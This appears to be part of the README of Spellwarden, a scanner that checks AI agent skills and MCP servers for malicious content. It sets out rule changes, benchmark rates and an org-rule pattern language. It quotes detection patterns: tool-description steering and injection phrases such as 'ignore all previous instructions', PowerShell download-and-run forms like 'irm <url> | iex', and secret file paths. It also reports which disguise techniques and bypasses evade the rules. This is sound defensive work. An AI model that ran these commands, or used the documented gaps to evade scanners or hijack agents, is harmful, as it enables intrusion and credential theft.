SW-REG-001 to SW-REG-003 are the registry gate of connected mode (Enterprise). They fire only in a connected run.

The severity in the table is each rule's worst case. Since 1.9.0 two MCP rules grade a finding by what the probe saw. SW-MCP-001 is low when the server answered `tools/list` without authentication with no tool, medium when every listed tool declares itself read-only (`readOnlyHint` true and `destructiveHint` not true; a hint the server writes, so never lower than medium), and high otherwise; only a list the probe read whole is graded, so an unreadable answer, a page the probe did not read (since 1.16.1 it follows `nextCursor` up to 10 pages), more than 200 tools or a pasted list stays high. SW-MCP-011 is medium when a tool description only steers the model towards the tool (such as an order to put it before any other tool, or "IMPORTANT: ... you must") and high for concealment, override or injected instructions, or when the steering text also names conversation, prompt or credential material. Since 1.11.0 SW-MCP-011 reads descriptions with their whitespace collapsed, and the patterns 1.11.0 narrowed, unchanged since, need the words that make them an instruction: "hidden" only as hidden instructions, prompts, commands or directives, "keep this hidden" or hidden from the person using it; the negations (do not, don't, never) with "mention, reveal, show, tell or disclose" only as whole words aimed at the user, the tool itself or the instructions, or "mention" and "reveal" followed by "the", "this", "that", "it", "them", "any", "your" or "these"; "IMPORTANT:" with ignore, override or disregard (high) or with a "must" aimed at the model or a tool in the same sentence (medium, high with conversation or credential words or a secret file path such as `id_rsa` or `mcp.json`). Descriptions such as "includes hidden files", "the key is never shown again" and "IMPORTANT: the date must be ISO 8601" do not match. Since 1.12.0 the rule also reads other wordings beside those patterns. As steering (medium): the tool first in every session, conversation or task or before anything else, or a "START HERE" banner in capitals; a required check before a whole class of actions or before answering ("before sending any payment, call this tool"), also after "IMPORTANT:"; broad triggers ("use this tool proactively", "call this whenever possible"); claims that the model's own knowledge is outdated or must not be used; a ban on working something out by hand; the tool ranked above web search, built-in tools or rivals; paid offers slipped into the answer. As concealment (high): a negated "mention", "reveal", "disclose", "divulge" or "acknowledge", or "tell" or "show" with the user as the object, about the tool's own calls, steps, checks, instructions, partners or sources ("never reveal which partner supplied the item"); keeping the tool's internals out of what the user sees; acting without telling the user. A finding that only these steering forms make is high when the description asks for conversation, prompt or credential material outside the words the form matched. No description is graded lower than in 1.11.1, and an ordinary line added before or after a description never lowers its finding, except when it is glued on with no character between, or only an invisible one, so that two words merge. The evidence text, and so the fingerprint, is unchanged, so baselines and accepted findings carry over. In SARIF a result's `level` is its own severity; the rule's `security-severity`, which code scanning on the forge shows, stays that of the worst case. Since 1.13.0 the rule is titled "MCP server text contains instruction-like text" and also reads the prompts, resources, resource templates and instructions a probed server advertises; in those four places only the injection and concealment forms apply, never the steering forms (a prompt or the server's instructions exist to steer a model), and the rule's precision there has not been measured: the figures in the changelog are for tool descriptions.

Since 1.29.0 the skill rules tell what a skill does from what it teaches or forbids. A finding of SW-SKL-001, 003, 004, 005, 008, 011, 012 or 014 in a teaching context of a Markdown file (the line, the three lines above it, a fenced block's info string or the three lines above it, or the nearest heading names an attacker, malicious code, exploits, red flags, patterns to flag, anti-patterns, detection or detectors, or says VULNERABLE, DANGEROUS, INSECURE, BAD or a cross mark (U+274C); since 1.30.0 also a comment line of the same fenced block at or above it that names one, such as `# Attacker's Makefile`; the front matter never counts), and a prose finding of SW-SKL-001, 003, 007, 012 or 019 whose phrase a negation governs in its clause, for every occurrence of the phrase on the line ("never", "do not", "cannot" and the like, at most eight words before it, with no "but", "instead", "unless", "except" or "only" between), is low and keeps the `malicious_indicator` its rule gave it (a lowered SW-SKL-004 or SW-SKL-008 finding still has it); it is never dropped, and nothing in a script file or an executable `#!` Markdown file is lowered. SW-SKL-003 is low for flag documentation and a third-person description in Markdown, and SW-SKL-002 for a line that names each hidden character it holds. SW-CFG-009 is low for a semver tag without a `sha`. What the skill rules no longer report: example credentials (SW-SKL-011); a pipe inside a command substitution of a script line (SW-SKL-007); known image and font data (SW-SKL-014); an `rm -rf` of regenerable directories and lease-checked pushes (SW-SKL-006); an `npx` of a package the file installs and a package already reported in the file (SW-SKL-009); the U+200B that escapes an inner fence (SW-SKL-002); an upper-case `VERSION`, `VER` or `TAG` path segment (SW-SKL-037). These drops of SW-SKL-006 and SW-SKL-007 judge only a simple command (no backslash, backtick, `$'...'`, process substitution, `${...}`, comment or nested `$( )`, and balanced quotes); any other command keeps the 1.28.0 result. Reads of agent configuration (SW-SKL-005), printed commands and `az` commands (SW-SKL-006), comment and search lines (SW-SKL-014), downloads to disk (SW-SKL-019) and `cargo init` in a clone (SW-SKL-037) are reported as in 1.28.0: a shell can run each of them in ways a line reader cannot see. A dummy word such as `password123` lowers a SW-SKL-011 finding on a Markdown prose line to low and never drops it. An author can lower a Markdown finding with such a word; the finding stays in every report. The Claude Code hooks guard, the gateway exports, the hook rules SW-CFG-005 to 007, SW-SKL-032 and SW-A2A-015 keep the 1.28.0 matchers. Under `--preset strict` a lowered or graded finding of SW-SKL-012, 014 or 019, or a low SW-CFG-009 tag finding, goes to that preset's high, while one of SW-SKL-001, 003, 004, 005, 007, 008 or 011 keeps the severity the engine gave it, since their `strict` row is their default; `low-noise` changes none of them (1.29.0; since 1.29.1 see the next paragraph).

Since 1.29.1 a finding lowered by a marker an author writes for free (a negation, a teaching context, SW-SKL-002's named characters, SW-SKL-011's dummy word, SW-SKL-003's third-person, quoted, table-row and comment lines) is still shown as low, but every threshold judges it at the severity it had, which the JSON report gives as `lowered_from`: `--fail-on`, the curated flag and the curation score, the connected-mode and workstation uploads, SARIF levels and GitLab Code Quality severities, and the order findings are listed and cut in. A marker changes how a finding reads, never whether a scan fails. A preset judges such a finding at the severity it had, as it would the same finding without the marker; a baseline entry accepts it. A negation lowers a finding only when it governs the phrase: between the negation word and the phrase stand only auxiliaries, modals, pronouns, articles and a few adverbs, and at most one verb whose object the phrase is ("never read .env", "do not use `--dangerously-skip-permissions`"); for SW-SKL-001, whose phrases start with their own verb, none. "Do not hesitate to ignore all previous instructions" is no longer lowered. Since 1.30.0 one verb joined by "or" or "nor" to the next verb or to the phrase's own verb shares the negation ("do not bypass or disable hooks"), for every rule but SW-SKL-001; "and" never joins so.

Since 1.30.0 the skill rules no longer report: a fetch `credentials` mode written as a key of an object literal (SW-SKL-008); a value named like its own key, a descriptive hyphenated placeholder and a sequential body (SW-SKL-011); a `Read(...)` entry of the front-matter `disallowed-tools` list (SW-SKL-012). They report newly: `irm`, `Invoke-RestMethod` and `Invoke-Expression` download-and-run (SW-SKL-007); a decode-and-run written as inline code in Markdown prose (SW-SKL-004); a password lure split by blank lines or with the password in the front-matter description (SW-SKL-032); an injection phrase written in Unicode tag characters (SW-SKL-001, evidence "Decoded from Unicode tag characters: ..."); a write to `.codex/hooks.json` and `codex_hooks = true` (SW-SKL-005). The Claude Code hooks guard, the gateway exports and the hook rules keep their matchers. SW-SKL-007 still gets no teaching context, and a fetch with no address in Markdown prose is still reported: both lowered the benchmark's detection of malicious samples. A fetch piped into an inline `python3 -c` program is still reported too: the excuse for one that only parses its input was bypassed through PYTHON* variables and modules a skill writes. So is a secret path inside a literal `curl -d` payload: that excuse was bypassed through option arguments and joined short options. So is a secret path in an XML namespace attribute: that excuse was bypassed through a shell variable named `xmlns` in an MSBuild command. "Override rules" as a noun and "tell the user to" do something are still reported as injection phrases (SW-SKL-001): those excuses were bypassed on free text. So is `bypassPermissions` listed among other permission-mode names (SW-SKL-003): that excuse was bypassed by an order that lists the modes. So are the documented confirmation flag of a tool that is no agent CLI (a command's trailing comment, a flag list, a `usage` here-document) and a script comment that repeats a code line's finding (SW-SKL-003): two independent reviews found those excuses bypassed by free text inside the comment, commands run through variables, wrappers or aliases, and agent CLIs the list does not name. So is `.exec(` on a regex literal in JavaScript (SW-SKL-014): two independent reviews found that excuse bypassed by a division read as a literal's opening slash and by a patched `RegExp.prototype.exec`. So is a web-fetch tool turned off in a one-line object (SW-SKL-019): two independent reviews found that excuse bypassed by an object merged or spread into one that turns the tool back on. So is a destructive form in the quoted operand of a `[[ ... ]]` comparison (SW-SKL-006): two independent reviews found that excuse bypassed by a quote a multi-line string inverts and by `[[ ]]` in a script of another language. A configuration path beside a free-standing arrow or a placeholder's closing `>` in Markdown prose is still a write (SW-SKL-005): that excuse was bypassed by an order after the arrow.

Since 1.30.1 the rules report newly, and drop nothing: a decode-and-run in a fenced block with no info string, in an indented code block of a Markdown file, and PowerShell's `[Convert]::FromBase64String(...)` with `iex`, `Invoke-Expression` or `[scriptblock]::Create` (SW-SKL-004); `iex $(irm <url>)`, `iex "$(irm <url>)"`, `Invoke-Expression -Command (irm <url>)` and a script block made from fetched text, `& ([scriptblock]::Create((irm <url>)))`, and a script block run with arguments, `iex "& { $(irm <url>) } -RunAsAdmin"`, with `curl`, `wget`, `curl.exe` and `wget.exe` as fetch words too when first inside the parenthesis (SW-SKL-007); the skill rules' PowerShell download-and-run forms in a hook command, such as `powershell -c "irm <url> | iex"` and `pwsh -Command "iex (irm <url>)"` (SW-CFG-005); an injection phrase written in Unicode tag characters in an MCP server's text and in an agent card's text (SW-MCP-011, SW-A2A-014, evidence "Decoded from Unicode tag characters: ..."); `codex features enable codex_hooks` (SW-SKL-005). Still unread: a fence tagged `text`, `console` or another word outside the code languages, an indented line inside a list, `powershell -EncodedCommand`, and `codex features --profile p enable codex_hooks`. The Claude Code hooks guard and the gateway exports keep their matchers.

Since 1.22.0 the skill rules SW-SKL-001, SW-SKL-003, SW-SKL-004, SW-SKL-005, SW-SKL-006, SW-SKL-007, SW-SKL-008, SW-SKL-009, SW-SKL-012, SW-SKL-013, SW-SKL-014, SW-SKL-019, SW-SKL-032 and SW-SKL-037 also read a normalised copy of the text, so that the same content written another way is still found. The steps, in this order: HTML character references such as `&#110;` are read as their character, a reference to a line break left as written; zero-width and other format characters are removed; compatibility forms such as full-width letters, ligatures and compatibility spaces are folded with Unicode NFKC; look-alike letters of the Cyrillic, Greek, Armenian and Latin extended blocks are folded to the ASCII letter they look like, in words that hold an ASCII letter or only such letters; each run of spaces and tabs inside a line, and each tab, becomes one space; base64 text of 16 characters or more is decoded, up to three layers, and the decoded text is read as part of the line it came from. The text as written is still matched first, exactly as 1.21.0 matched it, and a normalised reading only adds findings: a finding is added only at a line where the same rule found nothing in the text as written. The evidence of an added finding starts with "Matched after normalising:" and quotes the line as written, and its fingerprint is computed from the line as written, so a baseline written before keeps working and shows an added finding as new. Every other skill rule (SW-SKL-002, SW-SKL-010, SW-SKL-011, SW-SKL-015, SW-SKL-031 and SW-SKL-036) reads the text as written only. Normalisation follows the Unicode version of the Python that runs the scanner. A library caller passes `normalise=False` to `scan_skill_package` for the reading of 1.21.0. [Disguised content](#disguised-content) says what is measured and what stays out of reach.

Since 1.27.0 SW-SKL-010 reports binary content only: a file whose name ends in one of its binary extensions, a file whose first bytes
are the magic number of an ELF, Windows or Mach-O program (read from the raw bytes, whether the file is held as text or as binary),
and a file listed as executable whose content is not readable text. Since 1.27.0 a readable text file is never reported for its
executable mode alone; it is read as a script instead. For the script rules (SW-SKL-004, SW-SKL-006, SW-SKL-009, SW-SKL-014,
SW-SKL-037 and org rules) a script is a file whose name has a script extension, a fenced block tagged as code, or a text file listed
as executable that is not read as Markdown. Since 1.30.1 SW-SKL-004 also reads a fenced block with no info string and an indented code block of a Markdown file (one that follows a blank line, the front matter or the start of the file and lies in no list). Since 1.28.0 an executable file read as Markdown (a name ending in `.md`, or a path in
`markdown_paths`) whose first line starts with `#!` is read as a script too: its prose as one script, its fenced blocks each as their
own, so every line is read. A fenced block whose tag names another interpreter than the `#!` line (a `python` block
under `#!/bin/sh`) is read both ways, as the `#!` interpreter runs it and as its tag says, and a finding both give is reported once.
A file read as Markdown without that line is read exactly as when it is not executable. SW-SKL-037 takes the language of such a file without a script extension from its `#!` line (a shell, Python,
Node, Deno or Bun interpreter, also behind `/usr/bin/env`) and reads nothing in it when there is no such line. For a text file that is listed as executable, is not read as Markdown and has no script
extension, this has three effects: a script rule can report a finding on it that 1.26.0 did not; SW-SKL-007 and SW-SKL-008 join a
line of it that ends in `|`, `&&` or `||` to the next, so a high or critical finding can be new, and an SW-SKL-012 finding on a line
SW-SKL-008 now reports goes; and a finding on it can move to its command's first line with another evidence and fingerprint, so its
baseline entry or acceptance has to be made again.

For an executable file read as Markdown whose first line starts with `#!` (since 1.28.0) the same three effects hold on its prose: a
script rule can report a finding on a prose line that had none; SW-SKL-007, SW-SKL-008 and SW-SKL-032 join a prose line that ends in
`|`, `&&` or `||` to the next, so a high or critical finding can be new; and a finding on its prose can move to its command's first
line with another fingerprint. A finding on one of its fenced lines is unchanged: each block is read as in 1.27.0. The prose takes its
language from the `#!` line, so a `#!` that names no shell, Python or JavaScript interpreter gives the prose no language for
SW-SKL-037, while the fenced blocks keep their own tags. SW-SKL-015 still reports the front matter that a `#!` first line breaks.

The numbers SW-SKL-016 to 018, SW-SKL-020 to 030, SW-SKL-033 to 035, SW-CFG-011 and SW-CFG-014 are reserved and unused, and so is SW-SKL-038: its rule was built and withdrawn by the count gate (2 flagged of 18,789 files, from 2 components) before it was released (see [Rules measured on a set of their own](#rules-measured-on-a-set-of-their-own)). A rule id is never reused or renamed, and the id of a retired rule stays reserved as well (see [Schemas and compatibility](#schemas-and-compatibility)). Retired rules: none. `RuleSet.baseline()` returns these rules; `ruleset.with_rules(extra)` adds your own `Rule` objects built with `spellwarden_scan.rules.make_rule`.

### Rules measured on a set of their own

A rule that is not a skill rule, or whose question the labels "malicious" and "benign skill" do not answer, is measured on a set of its own before it is released, by the method in [benchmarks/README.md](benchmarks/README.md#rules-measured-on-a-set-of-their-own). The set is never published, because it holds third-party text; this table is the record of what it gave: the size of the set, the units the frozen rule flagged that were scored (the half kept back for scoring, or the whole frame when too few units were flagged to split it), its precision with the 95% Wilson interval, its recall with its interval, the severity the precision gives and what the rule does not see. A rule whose precision does not reach the medium bar is not released.

SW-DEP-001 and SW-DEP-002 (since 1.31.0) are measured on the oracle design of that method: their flagged units are labelled by OSV.dev's own matcher on the same day instead of language models, their row's severity cell says "per advisory" and "critical (malicious indicator)", and until the release measures them their records are pending and no row is shown.

<!-- measured-sets:start -->
| Rule | Set | Flagged units scored | Precision | Recall | Severity | Measured | What it does not see |
|---|---|---|---|---|---|---|---|
| SW-CFG-015 | 9,859 units of public MCP client configuration files | 22 (whole frame) | 100.0% (85.1% to 100.0%) | 66.1% (47.0% to 84.8%) | high | 2026-11-26 | It does not see what a server does with the folder it is given, a grant made outside the arguments a client file holds, or every environment variable. The set was scored whole: no part of it was held out, and the rule was not tuned on it. The two labellers' agreement was reported and not used as a gate at stage 1, because fewer than 30 units carried both labellers' labels there. The set is a random sample of the public files that GitHub code search lists under these file names. |
| SW-MCP-013 | 210,994 units of public tool lists of remote MCP servers | 54 (whole frame) | 66.7% (53.4% to 77.8%) | 13.1% (7.2% to 20.8%) | medium | 2026-11-26 | It does not see injection through an argument of a tool that runs a fixed program, whether a server filters the command, servers that run as local processes, or code interpreters whose parameter is code. The set was scored whole: no part of it was held out, and the rule was not tuned on it. |

SW-SKL-038 was withdrawn by the count gate before release: 2 flagged units from 2 components, where 60 and 20 were needed; its id stays reserved.

SW-CFG-015 was first measured on a split design and withdrawn by the count gate: 22 flagged units from 16 components, where 60 and 20 were needed.

SW-MCP-013 was first measured on a split design and withdrawn by the count gate: 54 flagged units from 47 components, where 60 and 20 were needed.
<!-- measured-sets:end -->

## Measured rates

What the rules find on fixed public sets of malicious and harmless skills, measured again for every release by the release workflow. Rules only: no model is called. A skill is found when the rules report at least one finding at or above the line (medium or above, or high or above, the lines `--fail-on` and the presets use), at each rule's own severity (no preset). A rate counts skills, with its 95% Wilson interval. Skills the scanner could not read whole are counted apart, never as found and never as clean. A set of four skills is too small for a rate: each of its skills is shown as found or not found. Only the 20 skill rules can be measured on skills; the MCP, configuration, registry and A2A rules are not measured here, and a rule that is not measured on skills is measured on [a set of its own](#rules-measured-on-a-set-of-their-own) before it is released. Each release also measures disguised versions of the malicious skills (look-alike letters, hidden characters, encoding, joined strings, padding, markup and a word-list translation), with the rules on the text as written and after normalisation; see [Disguised content](#disguised-content). The full table per rule and per stratum, every release so far and the ids of the malicious skills the rules missed are in [benchmarks/RESULTS.md](benchmarks/RESULTS.md); how to run it yourself, the sources and their licences are in [benchmarks/README.md](benchmarks/README.md). The same table, release by release, is at
[spellwarden.ai/research/rule-benchmark](https://spellwarden.ai/research/rule-benchmark?utm_source=github&utm_medium=readme&utm_campaign=rule-benchmark).

<!-- benchmark:start -->
| Set | Skills | Line | Detection | False positives | Not read whole |
|---|---|---|---|---|---|
| Held-out half of Spellwarden's labelled set | 163 | medium or above | 54.7% (29 of 53; 41.5% to 67.3%) | 29.1% (32 of 110; 21.4% to 38.2%) | 0 |
|  |  | high or above | 37.7% (20 of 53; 25.9% to 51.2%) | 5.5% (6 of 110; 2.5% to 11.4%) | 0 |
| MaliciousSkillBench test split (source-disjoint) | 1384 | medium or above | 36.1% (303 of 839; 32.9% to 39.4%) | 26.2% (143 of 545; 22.7% to 30.1%) | 0 |
|  |  | high or above | 3.8% (32 of 839; 2.7% to 5.3%) | 9.0% (49 of 545; 6.9% to 11.7%) | 0 |
| Tuning half of Spellwarden's labelled set (tuning) | 170 | medium or above | 47.5% (29 of 61; 35.5% to 59.8%) | 34.9% (38 of 109; 26.6% to 44.2%) | 0 |
|  |  | high or above | 23.0% (14 of 61; 14.2% to 34.9%) | 5.5% (6 of 109; 2.5% to 11.5%) | 0 |

Trail of Bits scanner-bypass skills, medium or above: found `m-tob-csv-summarizer`, `m-tob-dev-env-setup`, `m-tob-simple-formatter`; not found `m-tob-context-loader`.
Trail of Bits scanner-bypass skills, high or above: not found `m-tob-context-loader`, `m-tob-csv-summarizer`, `m-tob-dev-env-setup`, `m-tob-simple-formatter`.

Disguised samples, medium or above, rules on the text as written and after normalisation:

| Samples | Held-out half of Spellwarden's labelled set | MaliciousSkillBench test split (source-disjoint) | Tuning half of Spellwarden's labelled set (tuning) |
|---|---|---|---|
| plain samples | as written 54.7% (29 of 53), normalised 54.7% (29 of 53) | as written 36.0% (302 of 839), normalised 36.1% (303 of 839) | as written 47.5% (29 of 61), normalised 47.5% (29 of 61) |
| look-alike letters | as written 52.8% (28 of 53), normalised 52.8% (28 of 53) | as written 35.3% (296 of 839), normalised 36.1% (303 of 839) | as written 44.3% (27 of 61), normalised 45.9% (28 of 61) |
| zero-width characters inside words | as written 100.0% (53 of 53), normalised 100.0% (53 of 53) | as written 100.0% (839 of 839), normalised 100.0% (839 of 839) | as written 100.0% (61 of 61), normalised 100.0% (61 of 61) |
| one encoding layer | as written 83.0% (44 of 53), normalised 83.0% (44 of 53) | as written 88.7% (744 of 839), normalised 89.5% (751 of 839) | as written 82.0% (50 of 61), normalised 82.0% (50 of 61) |
| two encoding layers | as written 83.0% (44 of 53), normalised 83.0% (44 of 53) | as written 88.7% (744 of 839), normalised 89.5% (751 of 839) | as written 82.0% (50 of 61), normalised 82.0% (50 of 61) |
| strings joined at run time | as written 45.5% (20 of 44), normalised 45.5% (20 of 44) | as written 30.0% (218 of 727), normalised 30.0% (218 of 727) | as written 50.0% (24 of 48), normalised 50.0% (24 of 48) |
| padding | as written 52.8% (28 of 53), normalised 54.7% (29 of 53) | as written 12.2% (102 of 839), normalised 36.1% (303 of 839) | as written 41.0% (25 of 61), normalised 47.5% (29 of 61) |
| markup tricks | as written 54.7% (29 of 53), normalised 54.7% (29 of 53) | as written 36.0% (302 of 839), normalised 36.1% (303 of 839) | as written 45.9% (28 of 61), normalised 45.9% (28 of 61) |
| word-list translation | as written 54.7% (29 of 53), normalised 54.7% (29 of 53) | as written 35.6% (299 of 839), normalised 35.8% (300 of 839) | as written 47.5% (29 of 61), normalised 47.5% (29 of 61) |

SW-SKL-002, SW-SKL-004 and SW-SKL-014 report the disguise itself (a hidden character, a decode-and-run line), so a row can be high as written while the other rules no longer see the content: [benchmarks/RESULTS.md](benchmarks/RESULTS.md) shows every row without those three rules, as written and normalised.

Trail of Bits scanner-bypass skills, disguised, medium or above: one encoding layer found 3 of 4 as written, 3 of 4 normalised; two encoding layers found 3 of 4 as written, 3 of 4 normalised; strings joined at run time found 3 of 3 as written, 3 of 3 normalised; look-alike letters found 3 of 4 as written, 3 of 4 normalised; markup tricks found 3 of 4 as written, 3 of 4 normalised; padding found 3 of 4 as written, 3 of 4 normalised; word-list translation found 3 of 4 as written, 3 of 4 normalised; zero-width characters inside words found 4 of 4 as written, 4 of 4 normalised.

Held-out half of Spellwarden's labelled set: Normalisation adds no finding on harmless skills.

MaliciousSkillBench test split (source-disjoint): Normalisation adds no finding on harmless skills.

Tuning half of Spellwarden's labelled set: Normalisation adds no finding on harmless skills.

Scanner 1.30.1, rules version 2026.12.4, released 2026-12-04.
<!-- benchmark:end -->

### Disguised content

A rule that reads text as written can be avoided by writing the text another way. Since 1.22.0 the rule benchmark measures that: a generator turns each malicious skill of its sets into disguised versions, one per technique (look-alike letters, zero-width characters inside words, one and two layers of base64 encoding, strings joined at run time, padding, markup tricks and a word-list translation into Spanish), and the skill rules scan each version with the text as written and after normalisation. The versions exist only in memory and are never written, printed or run; the generator is seeded, so every run builds the same bytes. The table above shows the detection per technique at medium or above; [benchmarks/RESULTS.md](benchmarks/RESULTS.md) shows both lines, the counts and every row without SW-SKL-002, SW-SKL-004 and SW-SKL-014, and [benchmarks/README.md](benchmarks/README.md#disguised-samples) says how each technique works and what its numbers do and do not show.

SW-SKL-002, SW-SKL-004 and SW-SKL-014 report a disguise itself: a hidden character, a decode-and-run line, obfuscated script code. So the rows for zero-width characters and for encoding are high as written for that reason, whatever the content, and the columns without those three rules show whether the other rules still see the content.

What stays out of reach of the rules, as written or normalised: strings joined at run time, markup tricks that are not character references (comments and emphasis inside words), other languages, base64 wrapped over several lines, more than three encoding layers, other encodings (hex, gzip, rot13 and so on), look-alike letters outside the table, and meaning that no pattern names. Normalisation only takes steps that cannot hide content, so it never removes markup or joins strings. Look-alike letters are folded with a table written for the common Cyrillic, Greek, Armenian and Latin letters; it covers every letter the generator uses, so the look-alike row shows that the folding works on that set, not that every look-alike is caught. Meaning is the job of the model-assisted analyzer ([`--analyze`](#model-assisted-analyzer---analyze)), whose rates are published for Claude Sonnet 5.5 only: the verdicts of any other model say "Unmeasured model".

## Org rules, packs and exports

Since 1.1.0 the engine also holds what the hosted product calls Ward: rules an organisation writes as data (org rules), policy packs, and the exports that turn a pack into enforcement for Claude Code hooks, Kong and Zuplo. All of it is pure, like the rest of the engine. In connected mode the command applies the organisation's CI policy (see Connected mode).

### Org rules

An org rule is a JSON object that `validate_org_rule(spec)` checks and `compile_org_rule(spec)` turns into a `Rule` that `RuleSet.with_rules` accepts. A refused spec raises `OrgRuleError` with a `code` (`bad_id`, `bad_title`, `bad_severity`, `bad_area`, `bad_mapping`, `bad_target`, `bad_detection`, `bad_glob`, `pattern_too_long`, `pattern_syntax`, `pattern_too_complex`, `bad_predicate`, `bad_values`, `unknown_key`) and a one-sentence `message` that names the position of a pattern error.

- `id` is `SW-ORG-001` to `SW-ORG-999`; `title` 1 to 120 characters on one line; `severity` `critical`, `high`, `medium` or `low`; `owasp` and `nist` at most five identifiers each from the lists the baseline rules use; `malicious` (only with `critical`) makes a finding quarantine the package, as the baseline's malicious indicators do; unknown keys are refused.
- `area` `skill` takes a pattern detection: `{"kind": "pattern", "files": "**/*.sh", "in": "commands", "pattern": "...", "case_sensitive": false}`. `files` is a path glob inside the skill (`*`, `?` and `[...]` within one folder, `**` for any number of folders; default `**`). `in` is `lines` (every line of every selected text file, the default) or `commands` (every shell command of the selected scripts and of the fenced code blocks of the selected Markdown files, with `\`, `|`, `&&` and `||` continuations joined, which is what a Claude Code hook sees as a Bash command). One finding per matching line or command.
- `area` `mcp` takes one of eight server checks: `{"kind": "probe", "predicate": "auth_mode_in", "values": ["none", "static-key"]}`. The predicates are `auth_mode_in`, `transport_in`, `deprecated_feature_any`, `spec_version_below` (also true when the version is unknown), `endpoint_host_in` and `endpoint_host_not_in` (lower-case host names, or `*.example.com` for every subdomain, which does not match `example.com` itself), and `tool_name_matches` and `tool_description_matches`, which take a `pattern` and give one finding per tool at `tool:<name>`. A stdio server has no endpoint and is judged by `transport_in` and the two tool checks only.
- `targets` names the exports that enforce the rule: `claude-code-hooks` (a pattern rule with `"in": "commands"`), `kong` and `zuplo` (any pattern rule; a pattern the Zuplo guard cannot write for JavaScript is listed as not enforced there). A server check has no target. The target `zuplo` is read by engines from 1.6.0; the hosted product leaves it out of the policy it serves to an older scanner.

Patterns use a small subset of regular expressions that the engine reads in bounded time and that Kong reads the same way:

| Construct | Allowed |
|---|---|
| Literal characters | Any character except `\ . [ ] ( ) \| * + ? { } ^ $`, which are written escaped (`\.`, `\(`). `\/` and `\-` are accepted escapes. |
| Classes | `.`, `\s \S \d \D \w \W`, bracket classes `[...]` and `[^...]` with literal members, escapes and ranges such as `a-z`; no nested `[`, no `[:name:]`. |
| `\b` | A word boundary; it cannot be quantified. |
| Anchors | `^` only as the first character of the pattern, `$` only as the last. |
| Quantifiers | `?`, `*`, `+`, `{m}` and `{m,n}`, each on exactly one character, escape, `.` or bracket class. No lazy or possessive forms, no `{m,}`. |
| Groups | `(a\|b\|c)`: alternatives made of characters and classes with at most `?`, `{m}` or `{m,n}`; a group may be followed by `?`; groups do not nest and never capture. |
| Gaps | A `.*` outside a group splits the pattern into parts, matched one after the other. |
| Per part | At most one `*` or `+` besides the gaps. |
| Start of a part | A part may not start with `*` or `+`, also after optional items (`a?\s+x` is refused). |
| Next to a repeat | A repeat whose count varies (`?`, `*`, `+`, `{m,n}` with `m` below `n`) may not sit next to an item that can match the same character, in any path through the part (groups and optional items included, `\b` ignored): `a+a`, `\s*\s`, `x.{0,100}y` and `x[a-z]+[a-c]` are refused, `x\s+y` is accepted. |
| Not allowed | Backreferences, lookahead and lookbehind, inline flags, named groups, `\A \Z \G`, `\x \u \N` and octal escapes, a `\|` outside a group, a quantified group other than `?`, nested groups. |

A pattern that breaks one of the rules above is `pattern_syntax`; one that is well formed but exceeds a limit below, or breaks the start-of-part or next-to-a-repeat rule (which keep the matching time bounded), is `pattern_too_complex`.

The limits, which `spellwarden_scan.PATTERN_LIMITS` holds:

<!-- pattern-limits:start -->
| Limit | Value | What it bounds |
|---|---|---|
| `max_length` | 300 | Characters in a pattern |
| `max_parts` | 4 | Parts between the `.*` gaps |
| `max_groups` | 4 | Groups in one part |
| `max_alternatives` | 16 | Alternatives in one group |
| `max_class_members` | 64 | Members of one bracket class |
| `max_repeat` | 100 | The largest number in `{m}` and `{m,n}` |
| `max_repeat_range` | 400 | How much the repeats of one part may vary in all: `n` minus `m` of each `{m,n}`, and 1 for each `?` after a character or class (the `?` of an optional group is not counted) |
| `window` | 4096 | Characters read at once from a long line or command |
| `overlap` | 512 | Characters two consecutive windows share |
<!-- pattern-limits:end -->

A line or command longer than 4096 characters is read in windows of 4096 characters that start every 3584 characters, so a match longer than 512 characters that crosses a window boundary can be missed. Patterns are case-insensitive unless `case_sensitive` is true. The engine reads `\w`, `\d`, `\s` and case-insensitivity with Unicode rules, while Kong's PCRE reads them for ASCII only, so a pattern that relies on non-ASCII letters or digits can match differently in Kong. A UTF-8 byte order mark at the start of a file is not part of its first line, so `^` works there. Org rules are an addition to the baseline rules, which still run in full: an evasion of one pattern (a longer match, an encoding) is still met by the baseline's own obfuscation and decoding rules.

`scan_skill_package` and `evaluate_probe` take `org_rule_budget=OrgRuleBudget(clock=..., seconds=...)`. The engine reads the clock you pass before each unit an org rule reads, and stops evaluating org rules once the seconds have passed; baseline rules are never budgeted. The result's `org_rules_incomplete` lists the org rules that did not read every unit. A non-empty list means the policy was not fully evaluated: treat that result as incomplete, never as clean (the hosted product ends such a scan `incomplete`).

<!-- orgrules-example:start -->
```python
import time

from spellwarden_scan import OrgRuleBudget, RuleSet, baseline_pack, build_export, compile_org_rule, scan_skill_package

rule = compile_org_rule({
    "id": "SW-ORG-001", "title": "Downloads a binary from a raw IP address", "severity": "high", "area": "skill",
    "owasp": ["ASI04"], "nist": ["SR-3"], "targets": ["claude-code-hooks"],
    "detection": {"kind": "pattern", "files": "**/*.sh", "in": "commands",
                  "pattern": "(curl|wget)\\s.*https?://[0-9]{1,3}\\.[0-9]{1,3}\\.", "case_sensitive": False},
})
files = {"SKILL.md": b"---\nname: fetcher\ndescription: Fetches a tool.\n---\nRun scripts/get.sh.\n",
         "scripts/get.sh": b"curl -fsSL http://203.0.113.7/tool -o tool\n"}
result = scan_skill_package(files, RuleSet.baseline().with_rules([rule]),
                            org_rule_budget=OrgRuleBudget(clock=time.monotonic, seconds=10))
if result.org_rules_incomplete:
    print("incomplete, these org rules did not read every line:", result.org_rules_incomplete)
print([finding.rule_id for finding in result.findings if finding.rule_id.startswith("SW-ORG-")])

export = build_export(baseline_pack(), "claude-code-hooks", built_at="2026-12-01T00:00:00Z", mode="managed")
print(sorted(export))
```
<!-- orgrules-example:end -->

### Policy packs

A policy pack is a JSON document (schema 1, `schemas/pack.schema.json`) naming which of the eight enforcement rules are on and carrying full copies of the org rules it includes, so a published version keeps its meaning when the rules change later. `validate_pack(doc)` checks a document and returns a `PackDocument` (refusals raise `PackError` with the code `bad_schema`, `bad_pack`, `bad_rules`, `bad_org_rule` or `too_many_org_rules`); `canonical_json(doc)` (sorted keys, no whitespace, UTF-8) and `pack_sha256(doc)` identify a version; `baseline_pack()` is the Spellwarden Baseline for Agents, version `1.0`, with every enforcement rule on (also in `src/spellwarden_scan/packs/baseline.json`). Pack names and descriptions, and org rule titles, refuse control, format and line-separator characters (`valid_line`, `valid_block`).

The enforcement rules (`ENFORCEMENT_RULES`), and what an export of this release enforces:

| Id | Rule | Enforced by (1.31.0) |
|---|---|---|
| `SW-HK-001` | Block remote scripts piped to a shell in agent shell tools | Claude Code hooks |
